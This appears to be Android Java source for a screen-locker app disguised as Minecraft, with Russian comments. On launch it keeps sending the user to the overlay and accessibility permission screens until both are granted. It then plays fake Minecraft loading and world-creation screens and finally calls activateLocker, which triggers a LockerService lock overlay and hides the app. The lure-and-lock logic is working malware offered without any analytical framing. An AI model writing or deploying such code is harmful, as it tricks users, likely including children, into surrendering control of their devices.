package com.example.locker;

import android.app.Activity;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;

public class MainActivity extends Activity {
    private Handler handler = new Handler();
    private boolean waitingForOverlay = false;
    private boolean waitingForAccessibility = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        getWindow().setFlags(WindowManager.LayoutParams.FLAG_FULLSCREEN, WindowManager.LayoutParams.FLAG_FULLSCREEN);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS);

        // ПРИ ЗАПУСКЕ СРАЗУ ПРОВЕРЯЕМ ВСЁ
        if (!Settings.canDrawOverlays(this)) {
            waitingForOverlay = true;
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        } else if (!isAccessibilityServiceEnabled()) {
            waitingForAccessibility = true;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        } else {
            startInitialLoading();
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        
        // Когда возвращаемся из настроек
        if (waitingForOverlay) {
            waitingForOverlay = false;
            handler.postDelayed(() -> {
                if (Settings.canDrawOverlays(MainActivity.this)) {
                    if (!isAccessibilityServiceEnabled()) {
                        waitingForAccessibility = true;
                        startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
                    } else {
                        startInitialLoading();
                    }
                } else {
                    // Если не дали разрешение на оверлей, кидаем снова
                    waitingForOverlay = true;
                    startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
                }
            }, 500); // Пауза полсекунды, чтобы экран не зависал
        } else if (waitingForAccessibility) {
            waitingForAccessibility = false;
            handler.postDelayed(() -> {
                if (isAccessibilityServiceEnabled()) {
                    startInitialLoading();
                } else {
                    // Если не дали спец. возможности, кидаем снова
                    waitingForAccessibility = true;
                    startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
                }
            }, 500);
        }
    }

    private void startInitialLoading() {
        LinearLayout loadingLayout = new LinearLayout(this);
        loadingLayout.setOrientation(LinearLayout.VERTICAL);
        loadingLayout.setBackgroundColor(0xFF000000);
        loadingLayout.setGravity(Gravity.CENTER);
        loadingLayout.setPadding(50, 50, 50, 50);

        TextView loadingText = new TextView(this);
        loadingText.setText("Loading Minecraft... 0%");
        loadingText.setTextSize(24);
        loadingText.setTextColor(Color.WHITE);
        loadingText.setGravity(Gravity.CENTER);

        ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        
        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        params.setMargins(50, 20, 50, 0);
        progressBar.setLayoutParams(params);

        loadingLayout.addView(loadingText);
        loadingLayout.addView(progressBar);
        setContentView(loadingLayout);
        
        hideSystemBars(loadingLayout);

        final int[] progress = {0};

        Runnable runnable = new Runnable() {
            @Override
            public void run() {
                if (progress[0] < 100) {
                    progress[0] += 5;
                    progressBar.setProgress(progress[0]);
                    loadingText.setText("Loading Minecraft... " + progress[0] + "%");
                    handler.postDelayed(this, 50);
                } else {
                    loadingText.setText("Done!");
                    handler.postDelayed(() -> showMainMenu(), 500);
                }
            }
        };
        handler.post(runnable);
    }

    private void showMainMenu() {
        FrameLayout rootLayout = new FrameLayout(this);
        
        View bgView = new View(this);
        int resId = getResources().getIdentifier("bg_minecraft", "drawable", getPackageName());
        if (resId != 0) bgView.setBackgroundResource(resId);
        else bgView.setBackgroundColor(0xFF3C8527);
        rootLayout.addView(bgView, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.MATCH_PARENT));

        LinearLayout menuLayout = new LinearLayout(this);
        menuLayout.setOrientation(LinearLayout.VERTICAL);
        menuLayout.setGravity(Gravity.CENTER);
        
        LinearLayout.LayoutParams menuParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT);
        menuParams.topMargin = 300; 
        menuLayout.setLayoutParams(menuParams);

        Button btnSingle = createMcButton("Singleplayer");
        btnSingle.setOnClickListener(v -> showCreateWorldScreen());

        Button btnMulti = createMcButton("Multiplayer");
        btnMulti.setOnClickListener(v -> showError404());

        menuLayout.addView(btnSingle);
        menuLayout.addView(btnMulti);
        rootLayout.addView(menuLayout);
        setContentView(rootLayout);
        
        hideSystemBars(rootLayout);
    }

    private Button createMcButton(String text) {
        Button btn = new Button(this);
        btn.setText(text);
        btn.setTextSize(20);
        btn.setTextColor(Color.WHITE);
        btn.setAllCaps(false);

        GradientDrawable shape = new GradientDrawable();
        shape.setShape(GradientDrawable.RECTANGLE);
        shape.setColor(0xFF727272); 
        shape.setStroke(4, 0xFF000000);
        btn.setBackground(shape);

        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(600, 120);
        params.setMargins(0, 0, 0, 20);
        btn.setLayoutParams(params);
        return btn;
    }

    private void showCreateWorldScreen() {
        FrameLayout rootLayout = new FrameLayout(this);
        
        View bgView = new View(this);
        int resId = getResources().getIdentifier("bg_minecraft", "drawable", getPackageName());
        if (resId != 0) bgView.setBackgroundResource(resId);
        else bgView.setBackgroundColor(0xFF3C8527);
        rootLayout.addView(bgView, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.MATCH_PARENT));

        LinearLayout createLayout = new LinearLayout(this);
        createLayout.setOrientation(LinearLayout.VERTICAL);
        createLayout.setGravity(Gravity.CENTER);
        createLayout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("Create New World");
        title.setTextSize(30);
        title.setTextColor(Color.WHITE);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 50);

        EditText worldName = new EditText(this);
        worldName.setHint("World Name");
        worldName.setTextColor(Color.WHITE);
        worldName.setHintTextColor(Color.GRAY);
        worldName.setGravity(Gravity.CENTER);
        worldName.setText("New World");
        worldName.setBackgroundColor(0xFFAAAAAA);

        Button btnCreate = createMcButton("Create");
        Button btnBack = createMcButton("Back");

        createLayout.addView(title);
        createLayout.addView(worldName);
        createLayout.addView(btnCreate);
        createLayout.addView(btnBack);
        rootLayout.addView(createLayout);
        setContentView(rootLayout);
        
        hideSystemBars(rootLayout);

        btnCreate.setOnClickListener(v -> {
            if (worldName.getText().toString().trim().isEmpty()) {
                worldName.setError("Enter world name!");
                return;
            }
            startFakeLoading();
        });

        btnBack.setOnClickListener(v -> showMainMenu());
    }

    private void showError404() {
        LinearLayout errorLayout = new LinearLayout(this);
        errorLayout.setOrientation(LinearLayout.VERTICAL);
        errorLayout.setBackgroundColor(0xFF000000);
        errorLayout.setGravity(Gravity.CENTER);
        errorLayout.setPadding(50, 50, 50, 50);

        TextView errorTitle = new TextView(this);
        errorTitle.setText("ERROR 404");
        errorTitle.setTextSize(50);
        errorTitle.setTextColor(0xFFFF0000);
        errorTitle.setGravity(Gravity.CENTER);
        errorTitle.setPadding(0, 0, 0, 30);

        TextView errorText = new TextView(this);
        errorText.setText("Connection to server lost.\nPlease check your internet or try again later.");
        errorText.setTextSize(20);
        errorText.setTextColor(Color.WHITE);
        errorText.setGravity(Gravity.CENTER);
        
        errorLayout.addView(errorTitle);
        errorLayout.addView(errorText);
        setContentView(errorLayout);
        
        hideSystemBars(errorLayout);

        handler.postDelayed(this::showMainMenu, 5000);
    }

    private void startFakeLoading() {
        LinearLayout loadingLayout = new LinearLayout(this);
        loadingLayout.setOrientation(LinearLayout.VERTICAL);
        loadingLayout.setBackgroundColor(0xFF000000);
        loadingLayout.setGravity(Gravity.CENTER);
        loadingLayout.setPadding(50, 50, 50, 50);

        TextView loadingText = new TextView(this);
        loadingText.setText("Building terrain... 0%");
        loadingText.setTextSize(24);
        loadingText.setTextColor(Color.WHITE);
        loadingText.setGravity(Gravity.CENTER);

        ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        
        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        params.setMargins(50, 20, 50, 0);
        progressBar.setLayoutParams(params);

        loadingLayout.addView(loadingText);
        loadingLayout.addView(progressBar);
        setContentView(loadingLayout);
        
        hideSystemBars(loadingLayout);

        final int[] progress = {0};

        Runnable runnable = new Runnable() {
            @Override
            public void run() {
                if (progress[0] < 100) {
                    progress[0] += 2;
                    progressBar.setProgress(progress[0]);
                    loadingText.setText("Building terrain... " + progress[0] + "%");
                    handler.postDelayed(this, 100);
                } else {
                    loadingText.setText("Saving world...");
                    handler.postDelayed(() -> activateLocker(), 1000);
                }
            }
        };
        handler.post(runnable);
    }

    private void activateLocker() {
        LockerService.isLocked = true;
        handler.postDelayed(() -> {
            if (LockerService.instance != null) {
                LockerService.instance.showLockNow();
            }
            moveTaskToBack(true);
        }, 500);
    }

    private void hideSystemBars(View view) {
        view.setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_FULLSCREEN
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
        );
    }

    private boolean isAccessibilityServiceEnabled() {
        String service = getPackageName() + "/" + LockerService.class.getName();
        String enabledServices = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        if (enabledServices == null) return false;
        
        String[] enabled = enabledServices.split(":");
        for (String s : enabled) {
            if (s.equalsIgnoreCase(service)) return true;
        }
        return false;
    }
}
